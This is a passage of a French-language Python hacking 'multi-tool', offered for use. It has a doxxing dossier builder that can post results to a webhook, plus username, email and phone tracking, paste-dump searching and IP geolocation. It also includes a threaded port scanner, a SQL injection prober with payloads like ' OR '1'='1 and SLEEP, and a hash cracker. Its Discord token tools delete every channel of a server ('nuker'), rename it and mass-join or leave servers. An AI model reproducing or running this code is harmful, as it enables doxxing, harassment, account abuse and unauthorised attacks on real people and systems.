        ok("copie") if clip(TOOL_SITE) else warn("presse-papiers indisponible")
    pause()

ILLEGAL = {
    "streaming": ["https://french-stream.gg", "https://wiflix.com", "https://voir-anime.com",
                  "https://anime-sama.fr", "https://mangas-origines.fr"],
    "telechargement": ["https://1337x.to", "https://yts.mx", "https://libgen.is",
                       "https://annas-archive.org", "https://sci-hub.se"],
    "live tv": ["https://tv.garden", "https://freeshot.live", "https://daddylive.eu"],
    "roms / emulateurs": ["https://romsfun.com", "https://emulator.games", "https://vimm.net"],
    "logiciels": ["https://filecr.com", "https://getintopc.com", "https://nsaneforums.com"],
    "ebooks / bd": ["https://annas-archive.org", "https://getcomics.org", "https://readcomiconline.li"],
}

def illegal_website():
    while True:
        clear(); banner(CFG)
        keys = list(ILLEGAL)
        box("Illegal Website", [f"{WHT}{i+1}{R} {k}" for i, k in enumerate(keys)] + [f"{WHT}0{R} retour"])
        c = ask("categorie")
        if c == "0":
            return
        if not c.isdigit() or not (1 <= int(c) <= len(keys)):
            continue
        cat = keys[int(c) - 1]
        clear(); banner(CFG)
        box(cat, [f"{WHT}{i+1}{R} {u}" for i, u in enumerate(ILLEGAL[cat])])
        pick = ask("ouvrir lequel (entree = tous, 0 = retour)", "")
        if pick == "0":
            continue
        if not pick:
            for u in ILLEGAL[cat]:
                open_url(u); time.sleep(0.4)
            ok(f"{len(ILLEGAL[cat])} onglet(s)")
        elif pick.isdigit() and 1 <= int(pick) <= len(ILLEGAL[cat]):
            open_url(ILLEGAL[cat][int(pick) - 1]); ok("ouverture")
        pause()

def dork_urls(q):
    e = urllib.parse.quote_plus(q)
    return {
        "Google": f"https://www.google.com/search?q={e}",
        "Google dork pastebin": f"https://www.google.com/search?q=site%3Apastebin.com+%22{e}%22",
        "Google dork trello": f"https://www.google.com/search?q=site%3Atrello.com+%22{e}%22",
        "Google dork notion": f"https://www.google.com/search?q=site%3Anotion.site+%22{e}%22",
        "Google dork github": f"https://www.google.com/search?q=site%3Agithub.com+%22{e}%22",
        "Bing": f"https://www.bing.com/search?q=%22{e}%22",
        "DuckDuckGo": f"https://duckduckgo.com/?q=%22{e}%22",
        "Yandex": f"https://yandex.com/search/?text=%22{e}%22",
    }

def search_in_database():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    q = ask("chaine a chercher (email, pseudo, domaine, mot de passe)")
    if not q:
        return pause()
    info("interrogation des dumps publics...\n")
    hits = []
    try:
        r = requests.get(f"https://psbdmp.ws/api/v3/search/{urllib.parse.quote(q)}",
                         timeout=15, headers={"User-Agent": UA})
        if r.status_code == 200:
            d = r.json()
            out(f"psbdmp : {d.get('count', 0)} dump(s)")
            for it in (d.get("data") or [])[:10]:
                hits.append(f"https://pastebin.com/{it.get('id')}")
                print(f"  {GRN}paste{R} {it.get('id')}  {DIM}{it.get('tags', '')}{R}")
        elif r.status_code == 429:
            warn("psbdmp : rate-limit")
        else:
            warn(f"psbdmp : http {r.status_code}")
    except Exception as e:
        warn(f"psbdmp : {type(e).__name__}")

    print()
    info("dorks a ouvrir :")
    dorks = dork_urls(q)
    for k, u in dorks.items():
        out(f"{k:<22} {u}")
    log("search", {"q": q, "hits": hits})
    if hits and confirm("enregistrer les pastes dans search.txt", "o"):
        with open(os.path.join(BASE, "search.txt"), "a", encoding="utf-8") as f:
            f.write(f"# {q}\n" + "\n".join(hits) + "\n")
        ok("search.txt complete")
    if confirm("ouvrir les dorks dans le navigateur", "n"):
        for u in dorks.values():
            open_url(u); time.sleep(0.3)
    pause()

DOX_FIELDS = [
    ("nom", "nom complet"), ("pseudo", "pseudonymes"), ("email", "emails"),
    ("tel", "telephones"), ("ville", "ville / pays"), ("ip", "ip"),
    ("comptes", "comptes (discord, github, ...)"), ("famille", "entourage"),
    ("notes", "notes libres"),
]

def dox_create():
    clear(); banner(CFG)
    info("saisis ce que tu as, entree vide pour sauter\n")
    data = {}
    for key, label in DOX_FIELDS:
        v = ask(label)
        if v:
            data[key] = v
    if not data:
        warn("rien saisi")
        return pause()
    slug = re.sub(r"[^\w.-]", "_", (data.get("pseudo") or data.get("nom") or "cible"))[:32]
    path = os.path.join(BASE, f"dox_{slug}_{datetime.now():%Y%m%d_%H%M}.txt")
    lines = [f"DOX - {data.get('nom') or data.get('pseudo') or slug}",
             f"genere le {datetime.now():%d/%m/%Y %H:%M}", ""]
    for key, label in DOX_FIELDS:
        if key in data:
            lines.append(f"[{label}]")
            lines.append(data[key])
            lines.append("")
    if data.get("pseudo"):
        lines.append("[liens osint]")
        for k, u in dork_urls(data["pseudo"]).items():
            lines.append(f"{k}: {u}")
    open(path, "w", encoding="utf-8").write("\n".join(lines))
    ok(f"dox ecrite : {os.path.basename(path)}")
    log("dox", data)
    if confirm("copier le contenu", "o"):
        ok("copie") if clip("\n".join(lines)) else warn("presse-papiers indisponible")
    hook = CFG.get("webhook")
    if hook and confirm("envoyer au webhook", "n"):
        ok("envoye") if send_webhook(hook, content=f"```\n{chr(10).join(lines)[:1800]}\n```") else err("echec")
    pause()

def dox_tracker():
    clear(); banner(CFG)
    q = ask("pseudo, nom, email ou domaine a traquer")
    if not q:
        return pause()
    dorks = dork_urls(q)
    clear(); banner(CFG)
    box(f"Pistes - {q}", [f"{WHT}{i+1}{R} {k}" for i, k in enumerate(dorks)] + [f"{WHT}0{R} retour"])
    for k, u in dorks.items():
        out(f"{k:<22} {u}")
    if confirm("tout ouvrir", "o"):
        for u in dorks.values():
            open_url(u); time.sleep(0.3)
    if confirm("sauvegarder dans dox_tracker.txt", "o"):
        with open(os.path.join(BASE, "dox_tracker.txt"), "a", encoding="utf-8") as f:
            f.write(f"# {q} {datetime.now():%Y-%m-%d %H:%M}\n")
            for k, u in dorks.items():
                f.write(f"{k}\t{u}\n")
            f.write("\n")
        ok("sauvegarde")
    pause()

USERNAME_SITES = {
    "GitHub": "https://github.com/{}",
    "GitLab": "https://gitlab.com/{}",
    "Codeberg": "https://codeberg.org/{}",
    "Reddit": "https://www.reddit.com/user/{}",
    "Instagram": "https://www.instagram.com/{}/",
    "TikTok": "https://www.tiktok.com/@{}",
    "Twitter/X": "https://x.com/{}",
    "Twitch": "https://www.twitch.tv/{}",
    "Steam": "https://steamcommunity.com/id/{}",
    "Pinterest": "https://www.pinterest.com/{}/",
    "Telegram": "https://t.me/{}",
    "SoundCloud": "https://soundcloud.com/{}",
    "Medium": "https://medium.com/@{}",
    "DeviantArt": "https://www.deviantart.com/{}",
    "Vimeo": "https://vimeo.com/{}",
    "Behance": "https://www.behance.net/{}",
    "Dribbble": "https://dribbble.com/{}",
    "HackerNews": "https://news.ycombinator.com/user?id={}",
    "Replit": "https://replit.com/@{}",
    "YouTube": "https://www.youtube.com/@{}",
    "Patreon": "https://www.patreon.com/{}",
    "BuyMeACoffee": "https://buymeacoffee.com/{}",
    "Roblox": "https://www.roblox.com/user.aspx?username={}",
}

def _probe(site, url, user):
    try:
        r = requests.get(url, timeout=12, allow_redirects=True,
                         headers={"User-Agent": UA, "Accept-Language": "en"})
        if r.status_code == 200:
            low = r.text.lower()
            if "page not found" in low or "couldn't find" in low:
                return site, url, "?"
            return site, url, "trouve"
        if r.status_code == 404:
            return site, url, "libre"
        if r.status_code == 429:
            return site, url, "rate-limit"
        return site, url, f"http {r.status_code}"
    except Exception as e:
        return site, url, type(e).__name__

def username_tracker():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    user = ask("pseudo")
    if not user:
        return pause()
    info(f"{len(USERNAME_SITES)} plateformes, verification en cours...\n")
    rows = []
    with futures.ThreadPoolExecutor(max_workers=10) as ex:
        jobs = [ex.submit(_probe, s, u.format(urllib.parse.quote(user)), user)
                for s, u in USERNAME_SITES.items()]
        for j in futures.as_completed(jobs):
            site, url, st = j.result()
            rows.append((site, url, st))
            col = GRN if st == "trouve" else (DIM if st == "libre" else YEL)
            print(f"  {col}{st:<11}{R} {site:<14} {DIM}{url}{R}")
    found = [r for r in rows if r[2] == "trouve"]
    print()
    ok(f"{len(found)} profil(s) trouve(s) sur {len(rows)}")
    log("username", {"user": user, "found": [r[1] for r in found]})
    if found and confirm("sauvegarder les profils trouves", "o"):
        with open(os.path.join(BASE, f"osint_{user}.txt"), "w", encoding="utf-8") as f:
            for s, u, _ in found:
                f.write(f"{s}\t{u}\n")
        ok("fichier ecrit")
    pause()

DISPOSABLE = {
    "yopmail.com", "mailinator.com", "guerrillamail.com", "10minutemail.com",
    "tempmail.com", "temp-mail.org", "throwawaymail.com", "sharklasers.com",
    "getnada.com", "dispostable.com", "trashmail.com", "maildrop.cc",
    "jetable.org", "yopmail.fr", "grr.la", "spam4.me",
}

def _doh(name, rtype="MX"):
    try:
        r = requests.get("https://dns.google/resolve", timeout=10,
                         params={"name": name, "type": rtype}, headers={"User-Agent": UA})
        if r.status_code == 200:
            return r.json().get("Answer", [])
    except Exception:
        pass
    return []

def email_report(mail):
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[A-Za-z]{2,}", mail):
        err("syntaxe invalide")
        return None
    local, domain = mail.rsplit("@", 1)
    domain = domain.lower()
    h = hashlib.md5(mail.lower().encode()).hexdigest()
    report = {"mail": mail, "domain": domain}
    print(f"  {CYA}syntaxe{R}   valide")
    print(f"  {CYA}local{R}     {local}")
    print(f"  {CYA}domaine{R}   {domain}")
    prov = "inconnu"
    for p in ("gmail.com", "outlook.", "hotmail.", "yahoo.", "proton.", "icloud.com", "gmx.", "orange.fr", "free.fr", "laposte.net", "sfr.fr", "wanadoo.fr"):
        if domain.startswith(p) or domain == p:
            prov = domain
            break
    print(f"  {CYA}fournisseur{R} {prov}")
    report["provider"] = prov
    disp = domain in DISPOSABLE
    print(f"  {CYA}jetable{R}   {'oui' if disp else 'non'}")
    report["disposable"] = disp
    mx = [a.get("data", "") for a in _doh(domain, "MX")]
    print(f"  {CYA}mx{R}        {len(mx)} enregistrement(s)")
    for m in mx[:4]:
        out(m)
    report["mx"] = mx
    spf = [a.get("data", "") for a in _doh(domain, "TXT") if "v=spf1" in str(a.get("data", ""))]
    print(f"  {CYA}spf{R}       {'present' if spf else 'absent'}")
    report["spf"] = bool(spf)
    try:
        g = requests.get(f"https://www.gravatar.com/avatar/{h}?d=404", timeout=10,
                         headers={"User-Agent": UA})
        print(f"  {CYA}gravatar{R}  {'profil existant' if g.status_code == 200 else 'aucun'}")
        report["gravatar"] = g.status_code == 200
        if g.status_code == 200:
            report["gravatar_url"] = f"https://www.gravatar.com/{h}"
    except Exception:
        pass
    return report

def email_tracker():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    mail = ask("adresse email")
    if not mail:
        return pause()
    rep = email_report(mail)
    if not rep:
        return pause()
    print()
    info("pistes :")
    dorks = dork_urls(mail)
    for k, u in dorks.items():
        out(f"{k:<22} {u}")
    log("email", rep)
    if confirm("ouvrir les pistes", "n"):
        for u in dorks.values():
            open_url(u); time.sleep(0.3)
    pause()

def email_info():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    mail = ask("adresse email")
    if mail:
        email_report(mail)
    pause()

CODES = {
    "33": "France", "32": "Belgique", "41": "Suisse", "44": "Royaume-Uni",
    "1": "USA / Canada", "49": "Allemagne", "39": "Italie", "34": "Espagne",
    "351": "Portugal", "212": "Maroc", "213": "Algerie", "216": "Tunisie",
    "20": "Egypte", "90": "Turquie", "7": "Russie", "380": "Ukraine",
    "91": "Inde", "86": "Chine", "81": "Japon", "82": "Coree du Sud",
    "55": "Bresil", "52": "Mexique", "61": "Australie", "27": "Afrique du Sud",
    "234": "Nigeria", "221": "Senegal", "225": "Cote d'Ivoire", "237": "Cameroun",
}

def number_info():
    clear(); banner(CFG)
    raw = ask("numero (format international, ex +33612345678)")
    if not raw:
        return pause()
    num = re.sub(r"[^\d+]", "", raw)
    if num.startswith("00"):
        num = "+" + num[2:]
    if not num.startswith("+"):
        warn("pas d'indicatif, interpretation locale")
        num = "+" + num
    digits = num[1:]
    cc = None
    for c in sorted(CODES, key=len, reverse=True):
        if digits.startswith(c):
            cc = c
            break
    print()
    print(f"  {CYA}brut{R}       {raw}")
    print(f"  {CYA}normalise{R}  {num}")
    if cc:
        print(f"  {CYA}indicatif{R}  +{cc} ({CODES[cc]})")
        print(f"  {CYA}national{R}   0{digits[len(cc):]}")
    else:
        warn("indicatif inconnu")

    if _have("phonenumbers"):
        import phonenumbers
        try:
            p = phonenumbers.parse(num, None)
            print(f"  {CYA}valide{R}     {phonenumbers.is_valid_number(p)}")
            print(f"  {CYA}region{R}     {phonenumbers.region_code_for_number(p)}")
            print(f"  {CYA}operateur{R}  {phonenumbers.carrier.name_for_number(p, 'fr') or '?'}")
            print(f"  {CYA}fuseau{R}     {', '.join(phonenumbers.timezone.time_zones_for_number(p))}")
            print(f"  {CYA}format{R}     {phonenumbers.format_number(p, phonenumbers.PhoneNumberFormat.INTERNATIONAL)}")
            print(f"  {CYA}type{R}       {phonenumbers.number_type(p)}")
        except Exception as e:
            warn(str(e))
    else:
        warn("module phonenumbers absent (details limites)")
        if confirm("l'installer maintenant", "o"):
            if ensure("phonenumbers"):
                return number_info()

    print()
    info("pistes :")
    for k, u in {
        "whatsapp": f"https://wa.me/{digits}",
        "telegram": f"https://t.me/+{digits}",
        "truecaller": f"https://www.truecaller.com/search/fr/{digits}",
        "google": f"https://www.google.com/search?q=%22{digits}%22",
        "viber": f"viber://chat?number=%2B{digits}",
    }.items():
        out(f"{k:<12} {u}")
    if confirm("ouvrir whatsapp / truecaller / google", "n"):
        open_url(f"https://wa.me/{digits}")
        open_url(f"https://www.truecaller.com/search/fr/{digits}")
        open_url(f"https://www.google.com/search?q=%22{digits}%22")
    pause()

def ip_info():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    ip = ask("ip ou domaine")
    if not ip:
        return pause()
    try:
        d = requests.get(f"http://ip-api.com/json/{ip}?fields=66842623", timeout=12).json()
        if d.get("status") != "success":
            err(d.get("message", "echec"))
            return pause()
        for k, v in d.items():
            print(f"  {CYA}{k:<14}{R} {v}")
        log("ipinfo", d)
        if confirm("ouvrir sur une carte", "n"):
            open_url(f"https://www.google.com/maps?q={d.get('lat')},{d.get('lon')}")
    except Exception as e:
        err(str(e))
    pause()

def ip_port_scanner():
    clear(); banner(CFG)
    try:
        ip = socket.gethostbyname(ask("hote"))
    except Exception:
        err("resolution impossible"); return pause()
    spec = ask("ports (22,80,443 ou 1-1024)", "1-1024")
    try:
        ports = list(range(*[int(x) for x in spec.split("-")])) if "-" in spec else \
                [int(p) for p in spec.split(",")]
    except Exception:
        err("plage invalide"); return pause()
    threads_n = ask_int("threads", 300, 1, 1000)
    opened = []
    lock = threading.Lock()

    def probe(p):
        s = socket.socket(); s.settimeout(0.8)
        try:
            if s.connect_ex((ip, p)) == 0:
                with lock:
                    opened.append(p)
                try:
                    svc = socket.getservbyport(p)
                except Exception:
                    svc = "?"
                print(f"  {GRN}ouvert{R} {p:<6} {DIM}{svc}{R}")
        except Exception:
            pass
        finally:
            s.close()

    ok(f"scan {ip} - {len(ports)} port(s) - {threads_n} threads")
    idx = [0]
    def worker():
        while True:
            with lock:
                if idx[0] >= len(ports):
                    return
                p = ports[idx[0]]; idx[0] += 1
            probe(p)
    ts = [threading.Thread(target=worker, daemon=True) for _ in range(min(threads_n, len(ports)))]
    [t.start() for t in ts]; [t.join() for t in ts]
    print()
    ok(f"{len(opened)} port(s) ouvert(s)")
    if opened:
        print("  " + ", ".join(map(str, sorted(opened))))
    log("portscan", {"ip": ip, "opened": sorted(opened)})
    pause()

def ip_pinger():
    clear(); banner(CFG)
    host = ask("hote")
    if not host:
        return pause()
    port = ask_int("port de test", 443, 1, 65535)
    n = ask_int("nombre de tests", 4, 1, 50)
    ok_rtt, total, loss = [], 0, 0
    for i in range(n):
        s = socket.socket(); s.settimeout(3)
        t0 = time.perf_counter()
        try:
            s.connect((host, port))
            rtt = (time.perf_counter() - t0) * 1000
            ok_rtt.append(rtt); total += rtt
            print(f"  {GRN}ok{R}   seq={i+1} port={port} {rtt:.1f} ms")
        except Exception as e:
            loss += 1
            print(f"  {RED}perdu{R} seq={i+1} {type(e).__name__}")
        finally:
            s.close()
        time.sleep(0.3)
    print()
    if ok_rtt:
        ok(f"{len(ok_rtt)}/{n} reponses | min {min(ok_rtt):.1f} | moy {total/len(ok_rtt):.1f} | max {max(ok_rtt):.1f} ms")
    warn(f"{loss}/{n} perdu(s)")
    pause()

def _private(ip):
    p = [int(x) for x in ip.split(".")]
    return (p[0] == 10 or (p[0] == 172 and 16 <= p[1] <= 31) or
            (p[0] == 192 and p[1] == 168) or p[0] == 127 or p[0] >= 224)

def ip_generator():
    clear(); banner(CFG)
    n = ask_int("nombre d'ip", 10, 1, 1000)
    pub = confirm("publiques uniquement", "o")
    rows = []
    while len(rows) < n:
        ip = ".".join(str(random.randint(1, 254)) for _ in range(4))
        if pub and _private(ip):
            continue
        rows.append(ip)
    for ip in rows:
        print("  " + ip)
    ok(f"{len(rows)} ip(s)")
    if confirm("sauvegarder dans ips.txt", "o"):
        with open(os.path.join(BASE, "ips.txt"), "w", encoding="utf-8") as f:
            f.write("\n".join(rows) + "\n")
        ok("ips.txt ecrit")
    if confirm("copier", "o"):
        ok("copie") if clip("\n".join(rows)) else warn("presse-papiers indisponible")
    pause()

def get_your_ip():
    clear(); banner(CFG)
    pub = public_ip()
    box("Ton IP", [f"{CYA}publique{R} {pub}"])
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            print(f"  {CYA}locale{R}   {info[4][0]}")
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        print(f"  {CYA}interface{R} {s.getsockname()[0]}")
        s.close()
    except Exception:
        pass
    if pub != "?" and need_requests():
        try:
            d = requests.get(f"http://ip-api.com/json/{pub}?fields=country,city,isp,as",
                             timeout=8).json()
            if d.get("status") == "success":
                print(f"  {CYA}geo{R}      {d.get('city')}, {d.get('country')} / {d.get('isp')}")
        except Exception:
            pass
    if confirm("copier l'ip publique", "o"):
        ok("copie") if clip(pub) else warn("presse-papiers indisponible")
    pause()

SQL_PAYLOADS = ["'", '"', "'-- -", "')-- -", "' OR '1'='1", '" OR "1"="1',
                "' AND SLEEP(3)-- -", "1' AND SLEEP(3)-- -"]
SQL_ERRORS = ["sql syntax", "mysql_fetch", "you have an error in your sql",
              "warning: mysqli", "unclosed quotation", "ora-0", "postgresql",
              "pg::syntaxerror", "sqlite/jdbc", "microsoft ole db",
              "sequelizedatabaseerror", "syntax error at or near",
              "quoted string not properly terminated"]

def sql_vulnerability():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    url = ask("url avec parametre (ex https://site.tld/p?id=1)")
    if "?" not in url:
        warn("aucun parametre detecte, ajoute ?cle=valeur")
        return pause()
    base, qs = url.split("?", 1)
    params = urllib.parse.parse_qs(qs, keep_blank_values=True)
    if not params:
        err("parametres illisibles"); return pause()
    ok(f"{len(params)} parametre(s) teste(s)")
    try:
        r0 = requests.get(url, timeout=15, headers={"User-Agent": UA})
        ref_len, ref_txt = len(r0.text), r0.text.lower()
    except Exception as e:
        err(f"cible injoignable : {e}")
        return pause()
    findings = []
    for key, vals in params.items():
        orig = vals[0]
        for payload in SQL_PAYLOADS:
            test = dict(params)
            test[key] = [orig + payload]
            target = f"{base}?{urllib.parse.urlencode(test, doseq=True)}"
            t0 = time.perf_counter()
            try:
                r = requests.get(target, timeout=20, headers={"User-Agent": UA})
            except Exception:
                continue
            dt = time.perf_counter() - t0
            low = r.text.lower()
            hit = None
            for sig in SQL_ERRORS:
                if sig in low and sig not in ref_txt:
                    hit = f"erreur sql ({sig})"
                    break
            if not hit and dt >= 2.9 and "SLEEP" in payload:
                hit = f"time-based ({dt:.1f}s)"
            if not hit and abs(len(r.text) - ref_len) > max(80, ref_len * 0.25) and "OR" in payload:
                hit = f"boolean diff ({ref_len} -> {len(r.text)} o)"
            if hit:
                findings.append((key, payload, hit))
                print(f"  {GRN}vulnerable{R} {key} = {payload!r} -> {hit}")
                break
    print()
    if findings:
        ok(f"{len(findings)} parametre(s) suspect(s)")
        log("sqli", {"url": url, "findings": findings})
    else:
        warn("rien de concluant (cible peut filtrer les payloads)")
    pause()

SEC_HEADERS = ["strict-transport-security", "content-security-policy",
               "x-frame-options", "x-content-type-options", "referrer-policy",
               "permissions-policy"]
SCAN_PATHS = ["robots.txt", "sitemap.xml", ".env", ".git/HEAD", ".well-known/security.txt",
              "admin", "wp-login.php", "phpinfo.php", "server-status", "backup.zip"]

def website_scanner():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    raw = ask("url du site")
    if not raw:
        return pause()
    url = raw if raw.startswith(("http://", "https://")) else "https://" + raw
    try:
        r = requests.get(url, timeout=15, headers={"User-Agent": UA})
    except Exception as e:
        err(f"injoignable : {e}")
        return pause()
    print(f"  {CYA}statut{R}   {r.status_code}")
    for k in ("server", "content-type", "x-powered-by", "via", "set-cookie"):
        if r.headers.get(k):
            print(f"  {CYA}{k}{R} {r.headers[k][:110]}")
    print()
    info("en-tetes de securite :")
    for h in SEC_HEADERS:
        print(f"  {GRN}ok{R}      {h}" if h in r.headers else f"  {RED}absent{R}  {h}")
    if "server" in r.headers:
        out(f"banniere serveur : {r.headers['server']}")
    print()
    info("fichiers sensibles :")
    root = url.rstrip("/")
    for p in SCAN_PATHS:
        try:
            rr = requests.get(f"{root}/{p}", timeout=10, headers={"User-Agent": UA},
                              allow_redirects=False)
            if rr.status_code in (200, 301, 302, 403):
                col = GRN if rr.status_code == 200 else YEL
                print(f"  {col}{rr.status_code}{R} {p}")
        except Exception:
            continue
    log("webscan", {"url": url, "status": r.status_code,
                    "missing": [h for h in SEC_HEADERS if h not in r.headers]})
    pause()

def password_encrypted():
    clear(); banner(CFG)
    pw = ask("mot de passe")
    if not pw:
        return pause()
    b = pw.encode()
    print()
    for a in ("md5", "sha1", "sha224", "sha256", "sha384", "sha512", "sha3_256", "blake2b"):
        try:
            print(f"  {CYA}{a:<9}{R} {hashlib.new(a, b).hexdigest()}")
        except Exception:
            pass
    if confirm("copier le sha256", "o"):
        ok("copie") if clip(hashlib.sha256(b).hexdigest()) else warn("presse-papiers indisponible")
    pause()

WORDLIST = """123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon
123123 baseball abc123 football monkey letmein 696969 shadow master 666666 qwertyuiop
123321 mustang 1234567890 michael 654321 pussy superman 1qaz2wsx 7777777 fuckyou 121212
000000 qazwsx 123qwe killer trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer
harley batman andrew tigger sunshine iloveyou fuckme 2000 charlie robert thomas hockey
ranger daniel starwars klaster 112233 george asshole computer michelle jessica pepper
1111 zxcvbn 555555 11111111 131313 freedom 777777 pass fuckmylife maggie 159753 aaaaaa
ginger princess joshua cheese amanda summer love ashley 6969 nicole chelsea biteme matthew
access yankees 987654321 dallas austin thunder taylor matrix william corvette hello martin
heather secret merlin diamond 1234qwer gfhjkm hammer silver 222222 88888888 anthony justin
test bailey q1w2e3r4t5 patrick internet scooter orange 11111 golfer cookie richard samantha
bigdog guitar jackson whatever mickey chicken sparky snoopy maverick phoenix morgan camaro
sexy pegasus qwerty123 carlton freddy snowball mercedes misty admin ninja azerty azertyuiop
soleil fromage chocolat bonjour coucou voiture maison clavier grenouille
"""

def password_decrypted():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    h = ask("hash (md5, sha1 ou sha256)").lower().strip()
    if not h:
        return pause()
    algos = {32: "md5", 40: "sha1", 64: "sha256"}
    algo = algos.get(len(h))
    if not algo:
        warn("longueur non reconnue (32/40/64 attendus)")
        return pause()
    info(f"type {algo}, recherche locale...")
    words = WORDLIST.split()
    local = os.path.join(BASE, "wordlist.txt")
    if os.path.isfile(local):
        words += [l.strip() for l in open(local, encoding="utf-8", errors="replace") if l.strip()]
        out(f"{len(words)} mots charges")
    found = None
    for w in words:
        if hashlib.new(algo, w.encode()).hexdigest() == h:
            found = w
            break
    if found:
        ok(f"trouve localement : {found}")
    else:
        warn("absent de la wordlist locale")
        info("interrogation de md5.gromweb.com...")
        try:
            r = requests.get("https://md5.gromweb.com/", params={"string": h}, timeout=15,
                             headers={"User-Agent": UA})
            m = re.search(r'<em class="long-content string">([^<]+)</em>', r.text)
            if m:
                found = m.group(1)
                ok(f"trouve en ligne : {found}")
            else:
                warn("aucun resultat")
        except Exception as e:
            err(str(e))
    if found:
        log("hash", {"hash": h, "clair": found})
        if confirm("copier", "o"):
            ok("copie") if clip(found) else warn("presse-papiers indisponible")
    pause()

def soon():
    clear(); banner(CFG)
    box("Soon", [f"{DIM}emplacement reserve, pas encore implemente{R}", "",
                 "candidats :", f"{DIM}qr login, proxy rotator, captcha, scraping marchand{R}"])
    pause()

# ============================================================
#  DISCORD TOKEN TOOLS
# ============================================================
def _hdr(tok):
    return {"Authorization": tok, "User-Agent": UA, "Content-Type": "application/json"}

def _ask_token():
    return ask("token")

def _guilds(tok):
    try:
        r = requests.get("https://discord.com/api/v9/users/@me/guilds", timeout=15,
                         headers=_hdr(tok))
        if r.status_code != 200:
            err(f"http {r.status_code}")
            return []
        return r.json()
    except Exception as e:
        err(str(e))
        return []

def token_info_tool():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    d, st = token_info(tok)
    if not d:
        err(st)
        return pause()
    for k in ("username", "global_name", "id", "email", "phone", "verified",
              "mfa_enabled", "premium_type", "locale", "flags"):
        if k in d:
            print(f"  {CYA}{k:<14}{R} {d[k]}")
    try:
        g = requests.get("https://discord.com/api/v9/users/@me/guilds", timeout=15,
                         headers=_hdr(tok))
        print(f"  {CYA}serveurs{R}      {len(g.json()) if g.status_code == 200 else '?'}")
    except Exception:
        pass
    try:
        b = requests.get("https://discord.com/api/v9/users/@me/billing/subscriptions",
                         timeout=15, headers=_hdr(tok))
        print(f"  {CYA}abonnements{R}   {len(b.json()) if b.status_code == 200 else '?'}")
    except Exception:
        pass
    ok("token valide")
    log("tokeninfo", {"id": d.get("id"), "username": d.get("username")})
    pause()

def token_nuker():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    gs = _guilds(tok)
    if not gs:
        warn("aucun serveur accessible")
        return pause()
    for i, g in enumerate(gs[:30]):
        print(f"  {WHT}{i+1:>2}{R} {g.get('name')} {DIM}({g.get('id')}){R}")
    idx = ask_int("serveur a nuker", 1, 1, min(len(gs), 30))
    gid = gs[idx - 1]["id"]
    gname = gs[idx - 1].get("name")
    info(f"cible : {gname}")
    chans = []
    try:
        r = requests.get(f"https://discord.com/api/v9/guilds/{gid}/channels", timeout=15,
                         headers=_hdr(tok))
        chans = [c for c in r.json() if c.get("type") in (0, 2, 4, 5, 13, 15)]
    except Exception as e:
        err(str(e))
    ok(f"{len(chans)} salon(s)")
    if not confirm(f"supprimer ces {len(chans)} salons", "o"):
        return pause()
    dead = 0
    for c in chans:
        try:
            rr = requests.delete(f"https://discord.com/api/v9/channels/{c['id']}",
                                 timeout=15, headers=_hdr(tok))
            if rr.status_code in (200, 204):
                dead += 1
                print(f"\r  supprime {dead}/{len(chans)}", end="")
            elif rr.status_code == 429:
                time.sleep(float(rr.json().get("retry_after", 2)) + 0.5)
            time.sleep(0.45)
        except Exception:
            pass
    print()
    ok(f"{dead} salon(s) supprime(s)")
    if confirm("recreer des salons", "n"):
        base_name = ask("nom de base", "parasite")
        n = ask_int("nombre", 5, 1, 50)
        for i in range(n):
            try:
                requests.post(f"https://discord.com/api/v9/guilds/{gid}/channels",
                              json={"name": f"{base_name}-{i+1}", "type": 0},
                              timeout=15, headers=_hdr(tok))
                time.sleep(0.4)
            except Exception:
                pass
        ok("salons recrees")
    if confirm("renommer le serveur", "n"):
        new = ask("nouveau nom", "nuked by parasite")
        try:
            requests.patch(f"https://discord.com/api/v9/guilds/{gid}",
                           json={"name": new}, timeout=15, headers=_hdr(tok))
            ok("renomme")
        except Exception as e:
            err(str(e))
    log("nuke", {"guild": gid, "deleted": dead})
    pause()

def token_joiner():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    raw = ask("invite(s) (virgules pour plusieurs)")
    codes = [c.strip().split("/")[-1] for c in raw.split(",") if c.strip()]
    if not codes:
        return pause()
    delay = float(ask("delai entre les join (s)", "1.5") or 1.5)
    for code in codes:
        try:
            r = requests.post(f"https://discord.com/api/v9/invites/{code}",
                              timeout=15, headers=_hdr(tok), json={})
            if r.status_code in (200, 204):
                ok(f"rejoint {code}")
            elif r.status_code == 429:
                wait = float(r.json().get("retry_after", 3))
                warn(f"rate-limit, pause {wait:.1f}s")
                time.sleep(wait + 0.5)
            else:
                err(f"{code} : http {r.status_code} {r.text[:90]}")
        except Exception as e:
            err(f"{code} : {type(e).__name__}")
        time.sleep(delay)
    pause()

def token_leaver():
    if not need_requests():
        return pause()
    clear(); banner(CFG)
    tok = _ask_token()
    if not tok:
        return pause()
    gs = _guilds(tok)
    if not gs:
        warn("aucun serveur")
        return pause()
    for i, g in enumerate(gs[:40]):
        print(f"  {WHT}{i+1:>2}{R} {g.get('name')} {DIM}({g.get('id')}){R}")
    sel = ask("numeros (1,2,3 ou 'all')", "all")
    if sel.lower() == "all":
        targets = gs[:40]
    else:
        try:
            targets = [gs[int(x) - 1] for x in sel.split(",") if x.strip()]
        except Exception:
            err("selection invalide")
            return pause()
    if not confirm(f"quitter {len(targets)} serveur(s)", "o"):
        return pause()
    left = 0
    for g in targets:
        try:
            r = requests.delete(f"https://discord.com/api/v9/users/@me/guilds/{g['id']}",
                                timeout=15, headers=_hdr(tok), json={})
            if r.status_code in (200, 204):
                left += 1
